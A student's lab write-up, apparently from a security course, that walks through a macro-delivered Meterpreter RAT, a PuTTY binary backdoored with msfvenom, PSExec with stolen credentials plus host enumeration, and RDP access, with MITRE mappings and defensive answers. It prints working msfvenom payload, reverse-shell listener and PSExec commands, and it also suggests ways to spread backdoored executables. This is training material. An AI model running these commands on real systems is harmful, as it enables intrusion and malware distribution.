## Overview

After this lab I will be able to:

Create and embed malicious macros into Microsoft Office documents to deliver payloads
Backdoor legitimate Windows executables to maintain covert access
Use stolen credentials with Metasploit's PSExec module to gain remote access
Enumerate a compromised host using Meterpreter and identify valuable information for lateral movement
Establish initial access via Remote Desktop Protocol (RDP) using compromised credentials
Document each technique with screen recordings, command output, and explanations of attacker value



## Task 1


Commands:

```
# Makes the rat
msfvenom -p windows/meterpreter/reverse_http LHOST=10.0.17.36 LPORT=8008 -f exe > RAT.exe

# Sets up listener for the RAT
msfconsole -q
use exploit/multi/hadler
set paylods windows/meterpreter/reverse_http
set LHOST 10.0.17.36
set LPORT 8008
exploit -j
```

Video:

https://github.com/user-attachments/assets/1b89bbce-91ec-4947-adc9-0371facc45c3

how this macro achieves code execution

The AutoOpen name first tells Microsoft Word to run the macro when a document is open, when the macro runs it then downloads RAT.exe from the kali machine, and saves it to the document folder and then launches the RAT.exe file.

MITRE ATT&CK technique ID:

It has multiple!

T1566.001 -- Phishing: Spearphishing Attachment (the malicious Word doc as the delivery method)

T1204.002 -- User Execution: Malicious File (when the user opens the doc)

T1059.005 -- Command and Scripting Interpreter: Visual Basic ( The VBA maco itself is the code being executed

T1105 -- Ingress Tool Transfer ( downloading RAT.exe from the remote IP)


### Questions

**Why is the "AutoOpen" macro name significant?**

It tells Microsoft Word to run the code automatically the moment a document is opened, without having the need for any manual clicks or keyboard shortcuts

**What defensive measures can organizations implement to block macro-based attacks?**

The best way that I found is to set up organization wide group policies to disable all macros automatically across office applications and only allowing execution when it is strictly required

## Task 2

```
# Downloads putty
wget http://the.earth.li/~sgtatham/putty/latest/x86/putty.exe

# Creates the Payload
msfvenom -a x86 --platform windows -x putty.exe -k -p windows/meterpreter/reverse_tcp lhost=10.0.17.36 lport=8009 -e x86/shikata_ga_nai -i 3 -b "\x00" -f exe -o puttyX.exe

# Sets up listener
msfconsole -q
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST 10.0.17.36
set LPORT 8009
exploit -j

```

Video:

https://github.com/user-attachments/assets/bb568840-ef6f-4fdb-8b88-a2202586ff5e

how this technique achieves persistence and evasion: 

It does not have any persistence by itself, when the victim closes it or reboots it, the session is gone, the attacker would need to set up something extra to relaunch it automatically, like putting it in the startup folder, like what I did in a previous lab. For evasion, it scrambles to malicious code so antivirus cant recognize it by sight, it pretends to be PuTTy by using its name, it is a legitimate program with bad code stitched in, it stays hidden by acting like a normal app.

the MITRE ATT&CK technique ID:

T1027 -- Obfuscated Files or Information (The payload encoding, using Shikata Ga Nai)

T1027.009 -- Embedded Payloads (payload that is injected into a legit binary)

T1204.002 -- User Execution: Malicious File (Victim runs the trojanized exe)

T1036 -- Masquerading (renaming the payload to putty.exe to appear as the real tool)

More info:

https://www.offsec.com/metasploit-unleashed/backdooring-exe-files/

### Questions

**Why is it difficult for antivirus software to detect backdoored executables? **

Normal Antivirus looks at a list of know bad files, A new backdoor is not on that list yet so it walks right by, and if you were to change even a tiny bit of the file it would look like a completely new software. The malicious part is hidden inside a read program, the backdoored app is mostly real, and legitimate software that works as intended but with a small malicious piece tucked in.
 
**How could an attacker distribute a backdoored executable at scale?**

I think the easiest way is to publish the backdoored executable to a website, that is free to download, this would work for the desperate, who do not want to pay money for the real thing. The other way is send the file through email in hopes that a majority will fall for and download it.

**What is the risk of using unsigned or unverified software from third-party sources?**

It could contain a trojan or other malware which could infect your machine or the network that you are on, it has a strong potential to steal data.

### Image for fun

<img width="776" height="350" alt="image" src="https://github.com/user-attachments/assets/a5fce853-2187-4836-9b65-8c726183dc4c" />

I decided to run the malicious Putty.exe file through virustotal.com to see if it would see the backdoor trojan, it did! Good Job Virus Total!!

## Task 3

### Commands

```
# Setting PSEXEC
mfsconsole -q
use exploit/windows/smb/psexec
set RHOST 10.0.17.54
set SMBUser champuser
set SMBPASS <redacted>
set PAYLOAD windows/x64/meterpreter/reverse_https
set LHOST 10.0.17.36
set LPORT 8010

# maybe needed
set SMB::ProtocolVersion 2
```

```
# Setting up screenshare module
sessions <session_id>
ps # look for the pid of explore.exe
migrate <pid>
background
use post/multi/manage/screenshare
set SESSION <session_id>
run

```

### Enumeration commands

**Command:** ipconfig (Window shell command, run shell first)

**What it reveals to a hacker**

It would tell the hacker the Local IP, subnet, gateway, and DNS

**MITRE ATT&CK**

T1082 -- System Network Configuration Discovery

***

**Command:** sysinfo (meterpreter built in)

**What it reveals to a hacker**

It would tell the hacker the OS name, arch, hostname, and domain

**MITRE ATT&CK**

T1082 -- System Information Discovery

***

**Command:** ps (meterpreter built in)

**What it reveals to a hacker**

It tells the hacker what processes are running and who the owners of those processes are

**MITRE ATT&CK**

T1057 -- Process Discovery

***

**Command:** netstat -an (Window shell command, run shell first)

**What it reveals to a hacker**

It tells the hacker what active and listening connections and ports for those connections that exist

**MITRE ATT&CK**

T1049 -- System Network Connections Discovery

***

**Command:** getuid (meterpreter built in)

**What it reveals to a hacker**

It tells the hacker who they are running as, it would let them know the privilege level and whether you need to escalate before anything else

**MITRE ATT&CK**

T1033 -- System Owner/User Discovery

***

**Command:** getprivs (meterpreter built in)

**What it reveals to a hacker**

This shows the privileges that your current token holds, some privileges are exploitable on their own so this would let a hacker shape their next move

**MITRE ATT&CK**

-- No discovery technique that I could find, but T1134 -- Access Token Manipulation (This describes the abuse not discovery)

***

**Command:** systeminfo (Window shell command, run shell first)

**What it reveals to a hacker**

It dumps the full OS build and the installed hotfix list which a hacker could feed into a patch to exploit mapper to find missing patch privsc

**MITRE ATT&CK**

T1082 -- System Information Discovery

***

**Command:** arp -a  (Window shell command, run shell first)

**What it reveals to a hacker**

It tells the hacker what neighboring hosts recently contacted the machine

**MITRE ATT&CK**

T1016 (config) & T1018 -- Remote System Discovery

***

**Command:** net localgroup administrators (Window shell command, run shell first)

**What it reveals to a hacker**

It would tell the hacker what local accounts have local admin and basically creates a list of targets for the hacker to focus on

**MITRE ATT&CK**

T1069.001 -- Permission Groups Discovery: Local Groups

***

Video of all 9 commands being run:

https://github.com/user-attachments/assets/e4fa9446-a921-4f6b-ac78-aa49b6c3a693

Video Of screenshare module:


https://github.com/user-attachments/assets/1e5e1e3f-b585-4592-938f-d6e2e251a1b6

### Questions 

**Why would you use reverse_https instead of reverse_tcp? **

You would use it to blend in and to encrypt traffic, and most of the time bypasses firewalls

**Why is using a non-default port important for operational security? **

It stops easy targets, most times hackers will use automated tools that only check standard ports like 22 for SSH changing the port to a random one hides this, but a smart hacker can still carefully search the who system.

**Which of the 9 enumeration commands revealed the most valuable information for lateral movement and why? **

I would say "net localgroup administrators" is the best for lateral movement, if it reveals a domain account with local admin, this is perfect for lateral movement

**How does the getuid output confirm the stolen credential attack was successful?**

It tells you what the meterpreter sessions is currently running as, so if it runs as NT SYSTEM/AUTHORITY it means it worked because I used a privileged account

## Task 4

Command:
```
xfreerdp3 /v:<ip-of-target> /u:<username /p:<password> /dynamic-resolution
```

Video of connection:

https://github.com/user-attachments/assets/320bbf7d-d7af-462f-97b0-23f14da93e1b

**How a hacker uses RDP**

If a computer has RDP open to the internet a attacker can try login in from the outside, once they are inside, they can use a working username and password to jump from the first computer to other computers on the network

**MITRE ATT&CK**

T1021.001 -- Remote Services: Remote Desktop Protocol


### Questions

**How does an RDP session differ from a Meterpreter session in terms of attacker capabilities?**

RDP session provides a visual, graphical desktop interface, while a meterpreter session provides a stealthy in memory command and control interface

**Why is RDP a preferred method for attackers who want to interact with a graphical environment? **

It is built into windows, so the hacker does not need to install anything extra on the machine to interact with the graphical enviroment


**What network monitoring indicators would suggest unauthorized RDP access?**

I would say abnormal traffic spike on TCP port 3389, connections that originate from unexpected external IP address or unfamiliar geographic locations, and high volumes of failed login attempts followed by a sudden successful connection.

**How can organizations restrict RDP access to reduce the attack surface?**

Closing port 3389 is a good start, having users connect through a secure VPN, zero trust network access, or a secure access service edge solution before reaching any internal RDP resources, and setting up network segmentation


